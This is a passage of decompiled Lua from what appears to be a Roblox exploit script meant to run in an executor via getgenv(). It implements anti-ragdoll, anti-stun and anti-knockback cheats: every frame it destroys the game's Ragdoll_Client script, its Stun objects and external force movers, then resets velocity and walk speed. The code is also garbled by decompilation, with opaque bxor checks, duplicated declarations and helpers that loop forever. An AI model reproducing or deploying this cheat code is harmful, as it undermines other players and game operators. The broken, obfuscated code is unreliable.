							else
								return
							end
						end
					elseif r6 then
						if r12 then
							state = 68
						else
							pcall(function()
								getState()
							end)
							if not (r11) then
								return
							end
							state = 33
						end
					elseif r11 then
						state = 33
					else
						return
					end
				elseif state == 110 then
					local PlayerScripts = r132:FindFirstChild("PlayerScripts")
					if PlayerScripts then
						local Ragdolls = PlayerScripts:FindFirstChild("Ragdolls")
						if Ragdolls then
							Ragdoll_Client = Ragdolls:FindFirstChild("Ragdoll_Client")
							if Ragdoll_Client then
								if pcall(function()
									Ragdoll_Client:Destroy()
								end) then
									getgenv().RagdollClientKills = (getgenv().RagdollClientKills or 0) + 1
									Ragdoll2 = Character:FindFirstChild("Ragdoll")
									if Ragdoll2 then
										if pcall(function()
											Ragdoll2:Destroy()
										end) then
											local genv9 = getgenv()
											genv9.RagdollsCleared = (getgenv().RagdollsCleared or 0) + 1
										end
									end
									pcall((fab_6()))
									if not (r12) then
										getState2()
									end
									if not (r11) then
										return
									end
									local Stun3 = Character:FindFirstChild("Stun")
									if Stun3 then
										r2_23 = Stun3
										if pcall(function()
											r2_23:Destroy()
										end) then
											state = 76
										else
											state = 79
										end
									else
										r2_23 = r132:FindFirstChild("Stun")
										if r2_23 then
											if pcall(function()
												r2_23:Destroy()
											end) then
												state = 76
											else
												state = 79
											end
										else
											state = 79
										end
									end
								else
									Ragdoll = Character:FindFirstChild("Ragdoll")
									if Ragdoll then
										if pcall(function()
											Ragdoll:Destroy()
										end) then
											getgenv().RagdollsCleared = (getgenv().RagdollsCleared or 0) + 1
										end
									end
									pcall((fab_6()))
									if not (r12) then
										getState2()
									end
									if not (r11) then
										return
									end
									local Stun11 = Character:FindFirstChild("Stun")
									if Stun11 then
										r2_19 = Stun11
										if pcall(function()
											r2_19:Destroy()
										end) then
											state = 76
										else
											state = 79
										end
									else
										r2_19 = r132:FindFirstChild("Stun")
										if r2_19 then
											if pcall(function()
												r2_19:Destroy()
											end) then
												state = 76
											else
												state = 79
											end
										else
											state = 79
										end
									end
								end
							else
								state = 132
							end
						else
							Ragdoll4 = Character:FindFirstChild("Ragdoll")
							if Ragdoll4 then
								if pcall(function()
									Ragdoll4:Destroy()
								end) then
									getgenv().RagdollsCleared = (getgenv().RagdollsCleared or 0) + 1
								end
							end
							pcall((fab_6()))
							if not (r12) then
								getState2()
							end
							if not (r11) then
								return
							end
							local Stun9 = Character:FindFirstChild("Stun")
							if Stun9 then
								r2_17 = Stun9
								if pcall(function()
									r2_17:Destroy()
								end) then
									state = 76
								else
									state = 79
								end
							else
								r2_17 = r132:FindFirstChild("Stun")
								if r2_17 then
									if pcall(function()
										r2_17:Destroy()
									end) then
										state = 76
									else
										state = 79
									end
								else
									state = 79
								end
							end
						end
					else
						state = 132
					end
				elseif state == 76 then
					getgenv().StunsCleared = (getgenv().StunsCleared or 0) + 1
					state = 79
				elseif state == 79 then
					pcall((fab_12()))
					if Humanoid.WalkSpeed > 0 then
						local exitBranch = run__astra_forgen()
						if exitBranch == 3 then
							return
						end
					else
						local exitBranch = run__astra_forgen2()
						if exitBranch == 3 then
							return
						end
					end
				elseif state == 222 then
					local Name = r4_55.Name
					if getgenv().isScriptMover(Name) then
						state = 291
					else
						if pcall(function()
							r4_55:Destroy()
						end) then
							r5_28 = getgenv()
							r12_1 = getgenv().KnockbacksKilled
							if r12_1 then
								while true do
									r5_28.KnockbacksKilled = r12_1 + 1
									local t107_2202_1, t107_2202_1_2, t107_2202_1_3 = v_1()
									if not (t107_2202_1) then
										state = 293
										break
									end
									r4_55 = t107_2202_1_3
									if not (r4_55:IsA("BodyVelocity")) then
										state = 246
										break
									end
									local Name_6 = r4_55.Name
									if not (getgenv().isScriptMover(Name_6)) then
										if pcall(function()
											r4_55:Destroy()
										end) then
											r5_28, r12_1 = getKnockbacksKilled(r5_28, r12_1)
										end
									end
								end
							else
								state = 226
							end
						else
							state = 291
						end
					end
				elseif state == 291 then
					local t107_1656_1, t107_1656_1_2, t107_1656_1_3 = v_1()
					if t107_1656_1 then
						r4_55 = t107_1656_1_3
						if
							r4_55:IsA("BodyVelocity")
							or r4_55:IsA("BodyThrust")
							or r4_55:IsA("BodyForce")
							or r4_55:IsA("BodyPosition")
							or r4_55:IsA("LinearVelocity")
							or r4_55:IsA("VectorForce")
							or r4_55:IsA("BodyAngularVelocity")
						then
							state = 222
						end
					else
						state = 293
					end
				elseif state == 293 then
					pcall(function()
						HumanoidRootPart.AssemblyLinearVelocity = Vector3.new(0, assemblyLinearVelocity.Y, 0)
						HumanoidRootPart.AssemblyAngularVelocity = Vector3.zero
					end)
					return
				elseif state == 246 then
					if r4_55:IsA("BodyThrust") then
						state = 222
					else
						state = 247
					end
				elseif state == 247 then
					if r4_55:IsA("BodyForce") then
						while true do
							local Name_5 = r4_55.Name
							if not (getgenv().isScriptMover(Name_5)) then
								if pcall(function()
									r4_55:Destroy()
								end) then
									local genv28 = getgenv()
									genv28.KnockbacksKilled = (getgenv().KnockbacksKilled or 0) + 1
								end
							end
							local t107_1932_1, t107_1932_1_2, t107_1932_1_3 = v_1()
							if not (t107_1932_1) then
								state = 293
								break
							end
							r4_55 = t107_1932_1_3
							if not (r4_55:IsA("BodyVelocity") or r4_55:IsA("BodyThrust")) then
								state = 247
								break
							end
						end
					elseif r4_55:IsA("BodyPosition") then
						state = 222
					else
						state = 249
					end
				elseif state == 249 then
					if r4_55:IsA("LinearVelocity") then
						state = 265
					else
						state = 250
					end
				elseif state == 265 then
					local Name_4 = r4_55.Name
					if getgenv().isScriptMover(Name_4) then
						chooseNextState13()
					else
						if pcall(function()
							r4_55:Destroy()
						end) then
							local genv29 = getgenv()
							genv29.KnockbacksKilled = (getgenv().KnockbacksKilled or 0) + 1
							local t107_2125_1, t107_2125_1_2, t107_2125_1_3 = v_1()
							if t107_2125_1 then
								r4_55 = t107_2125_1_3
								if r4_55:IsA("BodyVelocity") or r4_55:IsA("BodyThrust") or r4_55:IsA("BodyForce") or r4_55:IsA("BodyPosition") then
									state = 265
								else
									state = 249
								end
							else
								state = 293
							end
						else
							chooseNextState13()
						end
					end
				elseif state == 250 then
					if r4_55:IsA("VectorForce") then
						while true do
							local Name_3 = r4_55.Name
							if not (getgenv().isScriptMover(Name_3)) then
								if pcall(function()
									r4_55:Destroy()
								end) then
									local genv30 = getgenv()
									genv30.KnockbacksKilled = (getgenv().KnockbacksKilled or 0) + 1
								end
							end
							local t107_2211_1, t107_2211_1_2, t107_2211_1_3 = v_1()
							if not (t107_2211_1) then
								state = 293
								break
							end
							r4_55 = t107_2211_1_3
							if
								r4_55:IsA("BodyVelocity")
								or r4_55:IsA("BodyThrust")
								or r4_55:IsA("BodyForce")
								or r4_55:IsA("BodyPosition")
								or r4_55:IsA("LinearVelocity")
							then
							else
								state = 250
								break
							end
						end
					elseif r4_55:IsA("BodyAngularVelocity") then
						state = 265
					else
						state = 294
					end
				elseif state == 226 then
					r12_2 = 0
					state = 227
				elseif state == 227 then
					r5_28.KnockbacksKilled = r12_2 + 1
					while true do
						local t107_2278_1, t107_2278_1_2, t107_2278_1_3 = v_1()
						if not (t107_2278_1) then
							state = 293
							break
						end
						r4_74 = t107_2278_1_3
						if
							r4_74:IsA("BodyVelocity")
							or r4_74:IsA("BodyThrust")
							or r4_74:IsA("BodyForce")
							or r4_74:IsA("BodyPosition")
							or r4_74:IsA("LinearVelocity")
							or r4_74:IsA("VectorForce")
							or r4_74:IsA("BodyAngularVelocity")
						then
							local Name_2 = r4_74.Name
							if not (getgenv().isScriptMover(Name_2)) then
								if pcall(function()
									r4_74:Destroy()
								end) then
									r5_28 = getgenv()
									r12_2 = getgenv().KnockbacksKilled
									if r12_2 then
										state = 227
										break
									end
									state = 226
									break
								end
							end
						end
					end
				elseif state == 132 then
					Ragdoll3 = Character:FindFirstChild("Ragdoll")
					if Ragdoll3 then
						if pcall(function()
							Ragdoll3:Destroy()
						end) then
							getgenv().RagdollsCleared = (getgenv().RagdollsCleared or 0) + 1
							pcall((fab_6()))
							if not (r12) then
								getState2()
							end
							if not (r11) then
								return
							end
							local Stun2 = Character:FindFirstChild("Stun")
							if Stun2 then
								r2_22 = Stun2
								if pcall(function()
									r2_22:Destroy()
								end) then
									state = 76
								else
									state = 79
								end
							else
								r2_22 = r132:FindFirstChild("Stun")
								if r2_22 then
									if pcall(function()
										r2_22:Destroy()
									end) then
										state = 76
									else
										state = 79
									end
								else
									state = 79
								end
							end
						else
							pcall((fab_6()))
							if not (r12) then
								getState2()
							end
							if not (r11) then
								return
							end
							local Stun10 = Character:FindFirstChild("Stun")
							if Stun10 then
								r2_20 = Stun10
								if pcall(function()
									r2_20:Destroy()
								end) then
									state = 76
								else
									state = 79
								end
							else
								r2_20 = r132:FindFirstChild("Stun")
								if r2_20 then
									if pcall(function()
										r2_20:Destroy()
									end) then
										state = 76
									else
										state = 79
									end
								else
									state = 79
								end
							end
						end
					else
						pcall((fab_6()))
						if not (r12) then
							getState2()
						end
						if not (r11) then
							return
						end
						local Stun = Character:FindFirstChild("Stun")
						if Stun then
							r2_14 = Stun
							if pcall(function()
								r2_14:Destroy()
							end) then
								state = 76
							else
								state = 79
							end
						else
							r2_14 = r132:FindFirstChild("Stun")
							if r2_14 then
								if pcall(function()
									r2_14:Destroy()
								end) then
									state = 76
								else
									state = 79
								end
							else
								state = 79
							end
						end
					end
				elseif state == 68 then
					if not r11 then
						return
					end
					if r13 then
						local Stun4 = Character:FindFirstChild("Stun")
						if Stun4 then
							local r2_7 = Stun4
							if pcall(function()
								r2_7:Destroy()
							end) then
								getgenv().StunsCleared = (getgenv().StunsCleared or 0) + 1
							end
							pcall((fab_12()))
							state = 33
						else
							Stun7 = r132:FindFirstChild("Stun")
							if Stun7 then
								if pcall(function()
									Stun7:Destroy()
								end) then
									state = 76
								else
									state = 79
								end
							else
								state = 79
							end
						end
					else
						state = 33
					end
				elseif state == 33 then
					if Humanoid.WalkSpeed > 0 then
						local exitBranch = run__astra_forgen()
						if exitBranch == 3 then
							return
						end
					else
						local exitBranch = run__astra_forgen2()
						if exitBranch == 3 then
							return
						end
					end
				elseif state == 75 then
					if pcall(function()
						r2_11:Destroy()
					end) then
						state = 76
					else
						state = 79
					end
				elseif state == 38 then
					local r2_3, r3_2 = pcall(r22)
					if r2_3 and r3_2 then
						r12 = true
					end
					local r2_5 = tick()
					r13_2 = r2_5 >= r31
					if r13_2 then
						r31 = r2_5 + (getgenv().AntiRagdollScanRate or 0.2)
						if r6 then
							state = 47
						else
							state = 46
						end
					elseif r6 then
						state = 47
					else
						state = 46
					end
				elseif state == 47 then
					if r13_2 then
						state = 110
					elseif r12 then
						state = 46
					else
						pcall(function()
							getState()
						end)
						if not (r11) then
							return
						end
						state = 51
					end
				elseif state == 46 then
					if not (r11) then
						return
					end
					state = 51
				elseif state == 51 then
					if r13_2 then
						local Stun5 = Character:FindFirstChild("Stun")
						if Stun5 then
							r2_10 = Stun5
							if pcall(function()
								r2_10:Destroy()
							end) then
								getgenv().StunsCleared = (getgenv().StunsCleared or 0) + 1
							end
						else
							r2_10 = r132:FindFirstChild("Stun")
							if r2_10 then
								if pcall(function()
									r2_10:Destroy()
								end) then
									getgenv().StunsCleared = (getgenv().StunsCleared or 0) + 1
								end
							end
						end
						pcall((fab_12()))
					end
					state = 33
				elseif state == 14 then
					local r2_4 = tick()
					r13_1 = r2_4 >= r31
					if r13_1 then
						r31 = r2_4 + (getgenv().AntiRagdollScanRate or 0.2)
						if r6 then
							state = 20
						else
							state = 19
						end
					elseif r6 then
						state = 20
					else
						state = 19
					end
				elseif state == 20 then
					if r13_1 then
						state = 110
					elseif r12 then
						state = 19
					else
						pcall(function()
							getState()
						end)
						if not (r11) then
							return
						end
						state = 24
					end
				elseif state == 19 then
					if not (r11) then
						return
					end
					state = 24
				elseif state == 24 then
					if r13_1 then
						local Stun8 = Character:FindFirstChild("Stun")
						if Stun8 then
							r2_9 = Stun8
							if pcall(function()
								r2_9:Destroy()
							end) then
								getgenv().StunsCleared = (getgenv().StunsCleared or 0) + 1
							end
						else
							r2_9 = r132:FindFirstChild("Stun")
							if r2_9 then
								if pcall(function()
									r2_9:Destroy()
								end) then
									getgenv().StunsCleared = (getgenv().StunsCleared or 0) + 1
								end
							end
						end
						pcall((fab_12()))
					end
					state = 33
				elseif state == 294 then
					chooseNextState13()
				end
			end
		end
		do
			local r67, r132
			local function fnR1109(...)
				if r132 + 258018736 == 94309055 then
					r132 = bit32.bxor(r132, 1315024607)
				end
				r67:Destroy()
			end
			local r67, r132, r22
			local function fnR2202(...)
				if r22 ~= 488304543 then
					r22 = bit32.bxor(r22, 3388822169)
				end
				r67.WalkSpeed = r132
			end
			local r67, r132, r22
			local function fnR4457(...)
				local r2_1 = r67:GetAttribute("Ragdoll")
				if r22 + 288815121 ~= 384672754 then
					r22 = bit32.bxor(r22, 2738030975)
					if r2_1 ~= true then
						return
					end
				elseif r2_1 ~= true then
					return
				end
				r67:SetAttribute("Ragdoll", r132[77])
			end
			local r67, r132, r22
			local function fnR2764(...)
				if r67.PlatformStand then
					r67.PlatformStand = r132[77]
				end
				if r22 + 156513948 ~= 227449038 then
					r22 = bit32.bxor(r22, 436467221)
				end
				if not r67.AutoRotate then
					r67.AutoRotate = true
				end
				local r2_1, humanoidStateType
				while true do
					r2_1 = r67:GetState()
					humanoidStateType = Enum.HumanoidStateType
					if r22 + 166422761 == 237357851 then
						break
					end
					r67.AutoRotate = true
				end
				if ((r2_1 ~= humanoidStateType.Physics) and (r2_1 ~= Enum.HumanoidStateType.FallingDown)) and (r2_1 ~= Enum.HumanoidStateType.Ragdoll) then
					return
				end
				r67:ChangeState(Enum.HumanoidStateType.GettingUp)
			end
		end
	end
	local r5 = 16
	local r7 = 0
	r132.Heartbeat:Connect(function()
		local state = 1
		local s6, s11, Character, HumanoidRootPart, Humanoid, s12, s13_1, s2_9, s13_2, s2_10, s13, s2_11, Stun4, ragdoll, s2_17, RagdollClient, ragdoll2, s2_14, s2_20, s2_22, ragdoll3, s2_19, ragdoll4, s2_23, assemblyLinearVelocity, s4_55, genv47, s12_1, s12_2, s4_74
		while true do
			local function fab_5()
				return function()
					if Character:GetAttribute("Ragdoll") ~= true then
						return
					end
					Character:SetAttribute("Ragdoll", false)
				end
			end
			local function fab_7()
				return function()
					if Character:GetAttribute("Stun") ~= true then
						return
					end
					Character:SetAttribute("Stun", false)
				end
			end
			local function getState3()
				if Humanoid.PlatformStand then
					Humanoid.PlatformStand = false
				end
				if not Humanoid.AutoRotate then
					Humanoid.AutoRotate = true
				end
				while true do
					Humanoid:GetState()
					Humanoid.AutoRotate = true
				end
			end
			local function chooseNextState14()
				local t107_2125_1, t107_2125_1_2, t107_2125_1_3 = v_1()
				if t107_2125_1 then
					s4_55 = t107_2125_1_3
					if s4_55:IsA("BodyVelocity") or s4_55:IsA("BodyThrust") or s4_55:IsA("BodyForce") or s4_55:IsA("BodyPosition") then
						state = 265
					else
						state = 249
					end
				else
					state = 293
				end
			end
			local function getState4()
				pcall(function()
					if Humanoid.PlatformStand then
						Humanoid.PlatformStand = false
					end
					if not Humanoid.AutoRotate then
						Humanoid.AutoRotate = true
					end
					while true do
						Humanoid:GetState()
						Humanoid.AutoRotate = true
					end
				end)
			end
			if state == 1 then
				s6 = getgenv().AntiRagdoll == true
				s11 = getgenv().AntiKnockback == true
				if not (s6 or s11) then
					return
				end
				Character = r22.Character
				if not Character then
					return
				end
				HumanoidRootPart = Character:FindFirstChild("HumanoidRootPart")
				Humanoid = Character:FindFirstChildOfClass("Humanoid")
				if not HumanoidRootPart then
					return
				end
				if not Humanoid then
					return
				end
				if Humanoid.Health <= 0 then
					return
				end
				s12 = false
				local scriptOwnsMovement = getgenv().ScriptOwnsMovement
				if type(scriptOwnsMovement) ~= "function" then
					if s12 then
						state = 63
					elseif r31 then
						state = 38
					else
						state = 63
					end
				else
					s12 = scriptOwnsMovement(HumanoidRootPart, Humanoid) == true
					if s12 then
						state = 14
					elseif r31 then
						state = 38
					else
						state = 14
					end
				end
			elseif state == 63 then
				local s2_2 = tick()
				s13 = s2_2 >= r7
				if s13 then
					local antiRagdollScanRate = getgenv().AntiRagdollScanRate
					if antiRagdollScanRate then
						r7 = s2_2 + antiRagdollScanRate
						if s6 then
							state = 110
						else
							state = 68
						end
					else
						r7 = s2_2 + 0.2
						if s6 then
							state = 110
						elseif s11 then
							local stun = Character:FindFirstChild("Stun")
							if stun then
								s2_11 = stun
								state = 75
							else
								s2_11 = r22:FindFirstChild("Stun")
								if s2_11 then
									state = 75
								else
									state = 79
								end
							end
						else
							return
						end
					end
				elseif s6 then
					if s12 then
						state = 68
					else
						pcall(function()
							getState3()
						end)
						if not (s11) then
							return
						end
						state = 33
					end
				elseif s11 then
					state = 33
				else
					return
				end
			elseif state == 110 then
				local PlayerScripts = r22:FindFirstChild("PlayerScripts")
				if PlayerScripts then
					local Ragdolls = PlayerScripts:FindFirstChild("Ragdolls")
					if Ragdolls then
						RagdollClient = Ragdolls:FindFirstChild("Ragdoll_Client")
						if RagdollClient then
							if pcall(function()
								RagdollClient:Destroy()
							end) then
								local genv31 = getgenv()
								genv31.RagdollClientKills = (getgenv().RagdollClientKills or 0) + 1
								ragdoll4 = Character:FindFirstChild("Ragdoll")
								if ragdoll4 then
									if pcall(function()
										ragdoll4:Destroy()
									end) then
										local genv35 = getgenv()
										genv35.RagdollsCleared = (getgenv().RagdollsCleared or 0) + 1
									end
								end
								pcall((fab_5()))
								if not (s12) then
									getState4()
								end
								if not (s11) then
									return
								end
								local stun = Character:FindFirstChild("Stun")
								if stun then
									s2_23 = stun
									if pcall(function()
										s2_23:Destroy()
									end) then
										local genv46 = getgenv()
										genv46.StunsCleared = (getgenv().StunsCleared or 0) + 1
									end
								else
									s2_23 = r22:FindFirstChild("Stun")
									if s2_23 then
										if pcall(function()
											s2_23:Destroy()
										end) then
											local genv46 = getgenv()
											genv46.StunsCleared = (getgenv().StunsCleared or 0) + 1
										end
									end
								end
							else
								ragdoll3 = Character:FindFirstChild("Ragdoll")
								if ragdoll3 then
									if pcall(function()
										ragdoll3:Destroy()
									end) then
										local genv34 = getgenv()
										genv34.RagdollsCleared = (getgenv().RagdollsCleared or 0) + 1
									end
								end
								pcall((fab_5()))
								if not (s12) then
									getState4()
								end
								if not (s11) then
									return
								end
								local stun = Character:FindFirstChild("Stun")
								if stun then
									s2_19 = stun
									if pcall(function()
										s2_19:Destroy()
									end) then
										local genv43 = getgenv()
										genv43.StunsCleared = (getgenv().StunsCleared or 0) + 1
									end
								else
									s2_19 = r22:FindFirstChild("Stun")
									if s2_19 then
										if pcall(function()
											s2_19:Destroy()
										end) then
											local genv43 = getgenv()
											genv43.StunsCleared = (getgenv().StunsCleared or 0) + 1
										end
									end
								end
							end
							state = 79
						else
							state = 132
						end
					else
						ragdoll = Character:FindFirstChild("Ragdoll")
						if ragdoll then
							if pcall(function()
								ragdoll:Destroy()
							end) then
								local genv33 = getgenv()
								genv33.RagdollsCleared = (getgenv().RagdollsCleared or 0) + 1
							end
						end
						pcall((fab_5()))
						if not (s12) then
							getState4()
						end
						if not (s11) then
							return
						end
						local stun = Character:FindFirstChild("Stun")
						if stun then
							s2_17 = stun
							if pcall(function()
								s2_17:Destroy()
							end) then
								local genv42 = getgenv()
								genv42.StunsCleared = (getgenv().StunsCleared or 0) + 1
							end
						else
							s2_17 = r22:FindFirstChild("Stun")
							if s2_17 then
								if pcall(function()
									s2_17:Destroy()
								end) then
									local genv42 = getgenv()
									genv42.StunsCleared = (getgenv().StunsCleared or 0) + 1
								end
							end
						end
						state = 79
					end
				else
					state = 132
				end
			elseif state == 79 then
				pcall((fab_7()))
				if Humanoid.WalkSpeed > 0 then
					state = 108
				elseif s12 then
					return
				else
					pcall(function()
						Humanoid.WalkSpeed = r5
					end)
					state = 109
				end
			elseif state == 132 then
				ragdoll2 = Character:FindFirstChild("Ragdoll")
				if ragdoll2 then
					if pcall(function()
						ragdoll2:Destroy()
					end) then
						local genv32 = getgenv()
						genv32.RagdollsCleared = (getgenv().RagdollsCleared or 0) + 1
						pcall((fab_5()))
						if not (s12) then
							getState4()
						end
						if not (s11) then
							return
						end
						local stun = Character:FindFirstChild("Stun")
						if stun then
							s2_22 = stun
							if pcall(function()
								s2_22:Destroy()
							end) then
								local genv45 = getgenv()
								genv45.StunsCleared = (getgenv().StunsCleared or 0) + 1
							end
						else
							s2_22 = r22:FindFirstChild("Stun")
							if s2_22 then
								if pcall(function()
									s2_22:Destroy()
								end) then
									local genv45 = getgenv()
									genv45.StunsCleared = (getgenv().StunsCleared or 0) + 1
								end
							end
						end
					else
						pcall((fab_5()))
						if not (s12) then
							getState4()
						end
						if not (s11) then
							return
						end
						local stun = Character:FindFirstChild("Stun")
						if stun then
							s2_20 = stun
							if pcall(function()
								s2_20:Destroy()
							end) then
								local genv44 = getgenv()
								genv44.StunsCleared = (getgenv().StunsCleared or 0) + 1
							end
						else
							s2_20 = r22:FindFirstChild("Stun")
							if s2_20 then
								if pcall(function()
									s2_20:Destroy()
								end) then
									local genv44 = getgenv()
									genv44.StunsCleared = (getgenv().StunsCleared or 0) + 1
								end
							end
						end
					end
				else
					pcall((fab_5()))
					if not (s12) then
						getState4()
					end
					if not (s11) then
						return
					end
					local stun = Character:FindFirstChild("Stun")
					if stun then
						s2_14 = stun
						if pcall(function()
							s2_14:Destroy()
						end) then
							local genv41 = getgenv()
							genv41.StunsCleared = (getgenv().StunsCleared or 0) + 1
						end
					else
						s2_14 = r22:FindFirstChild("Stun")
						if s2_14 then
							if pcall(function()
								s2_14:Destroy()
							end) then
								local genv41 = getgenv()
								genv41.StunsCleared = (getgenv().StunsCleared or 0) + 1
							end
						end
					end
				end
				state = 79
			elseif state == 68 then
				if not s11 then
					return
				end
				if s13 then
					local stun = Character:FindFirstChild("Stun")
					if stun then
						local s2_7 = stun
						if pcall(function()
							s2_7:Destroy()
						end) then
							local genv36 = getgenv()
							genv36.StunsCleared = (getgenv().StunsCleared or 0) + 1
						end
						pcall((fab_7()))
						state = 33
					else
						Stun4 = r22:FindFirstChild("Stun")
						if Stun4 then
							if pcall(function()
								Stun4:Destroy()
							end) then
								local genv40 = getgenv()
								genv40.StunsCleared = (getgenv().StunsCleared or 0) + 1
							end
						end
						pcall((fab_7()))
						if Humanoid.WalkSpeed > 0 then
							state = 108
						elseif s12 then
							return
						else
							pcall(function()
								Humanoid.WalkSpeed = r5
							end)
							state = 109
						end
					end
				elseif Humanoid.WalkSpeed > 0 then
					state = 108
				elseif s12 then
					return
				else
					pcall(function()
						Humanoid.WalkSpeed = r5
					end)
					state = 109
				end
			elseif state == 33 then
				if Humanoid.WalkSpeed > 0 then
					state = 108
				elseif s12 then
					return
				else
					pcall(function()
						Humanoid.WalkSpeed = r5
					end)
					state = 109
				end
			elseif state == 108 then
				r5 = Humanoid.WalkSpeed
				if s12 then
					return
				end
				local s11_1 = tonumber(getgenv().AntiKnockMaxSpeed) or 80
				assemblyLinearVelocity = HumanoidRootPart.AssemblyLinearVelocity
				if not (s11_1 < Vector3.new(assemblyLinearVelocity.X, 0, assemblyLinearVelocity.Z).Magnitude) then
					return
				end
				local s2_15, s3_22, s4_39 = ipairs(HumanoidRootPart:GetChildren())
				local ok, key, value = __astra_forgen(s2_15, s3_22, s4_39)()
				if ok then
					s4_55 = value
					if s4_55:IsA("BodyVelocity") then
						state = 222
					else
						if s4_55:IsA("BodyThrust") then
							state = 222
						else
							state = 247
						end
					end
				else
					state = 293
				end
			elseif state == 222 then
				local name = s4_55.Name
				if getgenv().isScriptMover(name) then
					state = 291
				else
					if pcall(function()
						s4_55:Destroy()
					end) then
						genv47 = getgenv()
						s12_1 = getgenv().KnockbacksKilled
						if s12_1 then
							while true do
								genv47.KnockbacksKilled = s12_1 + 1
								local t107_2202_1, t107_2202_1_2, t107_2202_1_3 = v_1()
								if not (t107_2202_1) then
									state = 293
									break
								end
								s4_55 = t107_2202_1_3
								if not (s4_55:IsA("BodyVelocity")) then
									state = 246
									break
								end
								local name = s4_55.Name
								if not (getgenv().isScriptMover(name)) then
									if pcall(function()
										s4_55:Destroy()
									end) then
										genv47, s12_1 = getKnockbacksKilled(genv47, s12_1)
									end
								end
							end
						else
							state = 226
						end
					else
						state = 291
					end
				end
			elseif state == 291 then
				local t107_1656_1, t107_1656_1_2, t107_1656_1_3 = v_1()
				if t107_1656_1 then
					s4_55 = t107_1656_1_3
					if
						s4_55:IsA("BodyVelocity")
						or s4_55:IsA("BodyThrust")
						or s4_55:IsA("BodyForce")
						or s4_55:IsA("BodyPosition")
						or s4_55:IsA("LinearVelocity")
						or s4_55:IsA("VectorForce")
						or s4_55:IsA("BodyAngularVelocity")
					then
						state = 222
					end
				else
					state = 293
				end
			elseif state == 293 then
				pcall(function()
					HumanoidRootPart.AssemblyLinearVelocity = Vector3.new(0, assemblyLinearVelocity.Y, 0)
					HumanoidRootPart.AssemblyAngularVelocity = Vector3.zero
				end)
				return
			elseif state == 246 then
				if s4_55:IsA("BodyThrust") then
					state = 222
				else
					state = 247
				end
			elseif state == 247 then
				if s4_55:IsA("BodyForce") then
					while true do
						local name = s4_55.Name
						if not (getgenv().isScriptMover(name)) then
							if pcall(function()
								s4_55:Destroy()
							end) then
								local genv48 = getgenv()
								genv48.KnockbacksKilled = (getgenv().KnockbacksKilled or 0) + 1
							end
						end
						local t107_1932_1, t107_1932_1_2, t107_1932_1_3 = v_1()
						if not (t107_1932_1) then
							state = 293
							break
						end
						s4_55 = t107_1932_1_3
						if not (s4_55:IsA("BodyVelocity") or s4_55:IsA("BodyThrust")) then
							state = 247
							break
						end
					end
				elseif s4_55:IsA("BodyPosition") then
					state = 222
				else
					state = 249
				end
			elseif state == 249 then
				if s4_55:IsA("LinearVelocity") then
					state = 265
				else
					state = 250
				end
			elseif state == 265 then
				local name = s4_55.Name
				if getgenv().isScriptMover(name) then
					chooseNextState14()
				else
					if pcall(function()
						s4_55:Destroy()
					end) then
						local genv49 = getgenv()
						genv49.KnockbacksKilled = (getgenv().KnockbacksKilled or 0) + 1
						local t107_2125_1, t107_2125_1_2, t107_2125_1_3 = v_1()
						if t107_2125_1 then
							s4_55 = t107_2125_1_3
							if s4_55:IsA("BodyVelocity") or s4_55:IsA("BodyThrust") or s4_55:IsA("BodyForce") or s4_55:IsA("BodyPosition") then
								state = 265
							else
								state = 249
							end
						else
							state = 293
						end
					else
						chooseNextState14()
					end
				end
			elseif state == 250 then
				if s4_55:IsA("VectorForce") then
					while true do
						local name = s4_55.Name
						if not (getgenv().isScriptMover(name)) then
							if pcall(function()
								s4_55:Destroy()
							end) then
								local genv50 = getgenv()
								genv50.KnockbacksKilled = (getgenv().KnockbacksKilled or 0) + 1
							end
						end
						local t107_2211_1, t107_2211_1_2, t107_2211_1_3 = v_1()
						if not (t107_2211_1) then
							state = 293
							break
						end
						s4_55 = t107_2211_1_3
						if not (s4_55:IsA("BodyVelocity") or s4_55:IsA("BodyThrust") or s4_55:IsA("BodyForce") or s4_55:IsA("BodyPosition") or s4_55:IsA("LinearVelocity")) then
							state = 250
							break
						end
					end
				elseif s4_55:IsA("BodyAngularVelocity") then
					state = 265
				else
					state = 294
				end
			elseif state == 226 then
				s12_2 = 0
				state = 227
			elseif state == 227 then
				genv47.KnockbacksKilled = s12_2 + 1
				while true do
					local t107_2278_1, t107_2278_1_2, t107_2278_1_3 = v_1()
					if not (t107_2278_1) then
						state = 293
						break
					end
					s4_74 = t107_2278_1_3
					if
						s4_74:IsA("BodyVelocity")
						or s4_74:IsA("BodyThrust")
						or s4_74:IsA("BodyForce")
						or s4_74:IsA("BodyPosition")
						or s4_74:IsA("LinearVelocity")
						or s4_74:IsA("VectorForce")
						or s4_74:IsA("BodyAngularVelocity")
					then
						local name = s4_74.Name
						if not (getgenv().isScriptMover(name)) then
							if pcall(function()
								s4_74:Destroy()
							end) then
								genv47 = getgenv()
								s12_2 = getgenv().KnockbacksKilled
								if s12_2 then
									state = 227
									break
								end
								state = 226
								break
							end
						end
					end
				end
			elseif state == 75 then
				if pcall(function()
					s2_11:Destroy()
				end) then
					local genv39 = getgenv()
					genv39.StunsCleared = (getgenv().StunsCleared or 0) + 1
				end
				state = 79
			elseif state == 38 then
				local s2_3, s3_2 = pcall(r31)
				if s2_3 and s3_2 then
					s12 = true
				end
				local s2_5 = tick()
				s13_2 = s2_5 >= r7
				if s13_2 then
					r7 = s2_5 + (getgenv().AntiRagdollScanRate or 0.2)
					if s6 then
						state = 47
					else
						state = 46
					end
				elseif s6 then
					state = 47
				else
					state = 46
				end
			elseif state == 47 then
				if s13_2 then
					state = 110
				elseif s12 then
					state = 46
				else
					pcall(function()
						getState3()
					end)
					if not (s11) then
						return
					end
					state = 51
				end
			elseif state == 46 then
				if not (s11) then
					return
				end
				state = 51
			elseif state == 51 then
				if s13_2 then
					local stun = Character:FindFirstChild("Stun")
					if stun then
						s2_10 = stun
						if pcall(function()
							s2_10:Destroy()
						end) then
							local genv38 = getgenv()
							genv38.StunsCleared = (getgenv().StunsCleared or 0) + 1
						end
					else
						s2_10 = r22:FindFirstChild("Stun")
						if s2_10 then
							if pcall(function()
								s2_10:Destroy()
							end) then
								local genv38 = getgenv()
								genv38.StunsCleared = (getgenv().StunsCleared or 0) + 1
							end
						end
					end
					pcall((fab_7()))
				end
				state = 33
			elseif state == 14 then
				local s2_4 = tick()
				s13_1 = s2_4 >= r7
				if s13_1 then
					r7 = s2_4 + (getgenv().AntiRagdollScanRate or 0.2)
					if s6 then
						state = 20
					else
						state = 19
					end
				elseif s6 then
					state = 20
				else
					state = 19
				end
			elseif state == 20 then
				if s13_1 then
					state = 110
				elseif s12 then
					state = 19
				else
					pcall(function()
						getState3()
					end)
					if not (s11) then
